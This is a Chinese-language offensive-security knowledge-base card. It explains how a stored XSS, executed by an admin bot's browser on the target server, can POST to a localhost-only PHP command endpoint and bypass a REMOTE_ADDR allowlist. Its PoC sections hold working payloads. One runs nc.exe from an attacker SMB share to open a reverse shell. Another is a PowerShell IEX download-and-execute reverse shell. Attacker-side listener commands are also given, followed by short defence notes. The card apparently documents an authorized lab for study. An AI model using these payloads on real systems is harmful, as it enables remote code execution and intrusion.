---
id: web-generic-xss-xhr-localhost-ip-allowlist-bypass-rce
title: 管理端 XSS 借 XHR 请求 localhost 管理端点绕过 REMOTE_ADDR 白名单（客户端 SSRF）并落地命令执行
type: scenario
domain: web
path: web/generic/xss
technique: xss-xhr-localhost-ip-allowlist-bypass-rce
tags:
- xss
- xhr
- ssrf
- localhost
- ip-allowlist
- rce
- admin-bot
- smb
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1201
  verified_at: '2026-12-14T01:04:41+08:00'
  notes: 已对照原文与截图核对：源码REMOTE_ADDR==::1才system($_POST[cmd])、XHR借本机浏览器请求backdoorchecker.php、UNC\smbserver执行nc.exe与PowerShell IEX两种载荷均与原文一致；卡片已强调触发浏览器须在目标本机这一关键前提；无比赛名与source字段。
url: /docs/web/generic/xss/web-generic-xss-xhr-localhost-ip-allowlist-bypass-rce/
draft: false
kb_aliases:
- XSS 打 localhost 管理接口
- 借管理员浏览器绕过 IP 白名单
- XSS 转 SSRF
- REMOTE_ADDR ::1 绕过
- 客户端 SSRF 命令执行
- XHR 调本地后台命令端点
---

## 一句话结论

当管理端点只校验 `$_SERVER['REMOTE_ADDR'] == "::1"`（或 127.0.0.1）就执行 `system($_POST['cmd'])`，而存储型 XSS 会在目标主机本机运行的浏览器（管理员机器人/无头浏览器）里执行时，XSS 中的 XHR POST 该端点，TCP 源地址就是 localhost，天然通过 IP 白名单——XSS 被转成「客户端 SSRF」，直接获得命令执行；命令可借 `||` 串联 UNC 路径从攻击者 SMB 共享执行 nc.exe 反弹，或 PowerShell IEX 下载脚本反弹。

## 原理

- **IP 白名单信任的是 TCP 源地址**：`REMOTE_ADDR == "::1"` 这类判断只说明请求来自本机回环。请求若由服务器本机浏览器发出，源地址就是 `127.0.0.1`/`::1`，与是谁"借用"浏览器无关。
- **为什么 XSS 能借用**：存储型 XSS 在管理员/机器人访问的页面执行，同源上下文可用 `XMLHttpRequest` 携带 Cookie、任意方法/头/body 请求站内端点（相对路径 `backdoorchecker.php` 即同源），于是把"只有本机能访问"的管理接口暴露给 XSS 脚本。
- **前置条件常被忽略**：若 XSS 在攻击者自己的浏览器执行，请求源是攻击者 IP，白名单不放行；该手法成立的关键是触发 XSS 的浏览器运行在目标服务器本机（常见于管理员机器人/无头浏览器，或服务器上的桌面浏览器）。
- **命令执行载荷**：`cmd=dir xxx || \\10.10.16.21\ica\nc.exe -e cmd.exe 10.10.16.21 9999`——Windows cmd 中 `||` 表示前一条命令失败才执行后一条，`\\host\share\file.exe` 是 UNC 路径，系统会通过 SMB 到攻击者的 smbserver 拉取并执行 nc.exe，回连攻击者监听端口；也可 `cmd=dir| powershell -c "iex (New-Object Net.WebClient).DownloadString('http://attacker/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress ... -Port ..."`。
- **长度限制的处理**：XSS 注入框有字数限制时，把完整 XHR 逻辑写进外部 JS 文件，页面只注入 `<script src="http://attacker/reverse.js"></script>`，脚本内再向 localhost 端点发请求。
- **危害**：从 XSS 直接升级为服务器命令执行/反弹 shell，且绕过了"仅本机可访问"这一常见的弱防护假设。

## 触发条件

- 存在会在目标主机本机浏览器中执行的 XSS（管理员机器人/无头浏览器/服务器桌面浏览器）。
- 站内存在仅凭 `REMOTE_ADDR` 为 localhost 就放行的高危端点（命令执行、调试、管理操作），且请求参数/方法可由 XHR 控制。
- 命令执行变体：Windows 目标可出站 SMB（UNC 执行 nc.exe）或可出站 HTTP（PowerShell 下载）；攻击者可控 SMB/HTTP 服务。
- 浏览器与端点同源或允许跨域（同源 XHR 最直接）。

## 利用步骤

1. 通过源码审计/泄露源码确认端点逻辑：`if($_SERVER['REMOTE_ADDR'] == "::1"){ system($_POST['cmd']); }`。
2. 在管理端可展示处（标题、备注等）写入存储型 XSS；确认触发者是服务器本机的浏览器/机器人。
3. 注入 XHR payload：POST 到 `backdoorchecker.php`，body 放 `cmd=dir xxx || \\ATTACKER\share\nc.exe -e cmd.exe ATTACKER 9999`。
4. 攻击机用 impacket `smbserver.py` 共享 nc.exe，`nc -lvvp 9999` 监听，等待机器人触发后回连。
5. 长度受限时改用外部 JS：`<script src="http://attacker/reverse.js"></script>`，脚本内完成 XHR 调用；Windows 目标可用 PowerShell IEX 变体。

## PoC

```html
<!-- 直接注入：借 localhost 浏览器调用命令端点 -->
<script>
var x = new XMLHttpRequest();
x.open("POST", "backdoorchecker.php", true);
x.setRequestHeader("Content-type", "application/x-www-form-urlencoded");
x.send('cmd=dir xxx || \\\\10.10.16.21\\ica\\nc.exe -e cmd.exe 10.10.16.21 9999');
</script>
```

```javascript
// 外链 reverse.js：长度受限时使用；PowerShell IEX 变体
function paintfunc(){
    var http = new XMLHttpRequest();
    var url = 'http://localhost/admin/backdoorchecker.php';
    var params = 'cmd=dir| powershell -c "iex (New-Object Net.WebClient).DownloadString(\'http://10.10.16.21:8000/Invoke-PowerShellTcp.ps1\');Invoke-PowerShellTcp -Reverse -IPAddress 10.10.16.21 -Port 9969"';
    http.open('POST', url, true);
    http.setRequestHeader('Content-type', 'application/x-www-form-urlencoded');
    http.send(params);
}
paintfunc();
```

```bash
# 攻击机：共享 nc.exe 并监听
smbserver.py ica /path/to/nc_dir
nc -lvvp 9999
```

说明：payload 取自原文实测（授权靶场），未在本机复跑；`||` 依赖 dir 失败触发，实际可按目标命令调整。

## 变体与关联

- [[web-generic-xss-xhr-file-protocol-local-file-read]]：同一「服务器本机浏览器」前提下的另一利用——XHR file:// 读本地文件。
- [[web-generic-xss-headless-admin-bot-inapp-comment-echo-exfil]]：无头管理员机器人触发 XSS 的典型场景与站内回显。
- [[web-generic-ssrf-curl-gopher-loopback-admin]]、[[web-generic-ssrf-curl-307-308-method-preserve-internal-post]]：服务端 SSRF 打回环管理端点，与本卡「浏览器作为请求发起方」互补。
- 变体：UNC 执行可换成 PowerShell `IEX (New-Object Net.WebClient).DownloadString(...)`、`certutil` 下载、mshta 等；XHR 可换成 fetch（同源）；端点无命令执行时也可做管理操作/信息读取。
- 边界：XSS 在攻击者自己浏览器触发（源 IP 不符）、端点有额外认证/CSRF token、浏览器与目标不同源且 CORS 不允许、目标不能出站 SMB/HTTP 时失效。

## 检测与防御

- **认证修复**：管理端点不能只凭 `REMOTE_ADDR` 信任，必须有独立认证/令牌；命令类功能加二次校验与白名单。
- **XSS 根因**：输出编码、CSP；管理端展示内容严格转义。
- **机器人隔离**：管理员机器人/无头浏览器与生产网络、凭据隔离；限制其出站（SMB/HTTP）。
- **检测**：Web 日志中 localhost 来源的异常 POST 到管理端点；SMB 出站连接（`\\attacker\share\*.exe`）与 PowerShell 下载特征；页面出现向 `localhost`/`127.0.0.1` 发起的 XHR 代码。
